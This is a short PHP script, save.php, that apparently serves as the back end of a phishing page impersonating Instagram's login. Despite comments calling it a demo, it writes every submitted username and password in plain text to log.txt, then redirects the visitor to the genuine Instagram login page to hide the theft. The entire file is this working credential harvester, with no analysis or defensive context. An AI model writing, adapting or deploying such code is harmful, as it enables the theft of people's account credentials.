<!-- save.php (for demo purposes only) -->
<?php
  $user = $_POST['username'];
  $pass = $_POST['password'];

  // Log to file (for demo/testing ONLY—DO NOT USE for real data)
  file_put_contents("log.txt", "Username: $user | Password: $pass\n", FILE_APPEND);
  echo "<h2>Test complete. You can now check log.txt</h2>";

  header("Location: https://www.instagram.com/accounts/login/");
  exit;
?>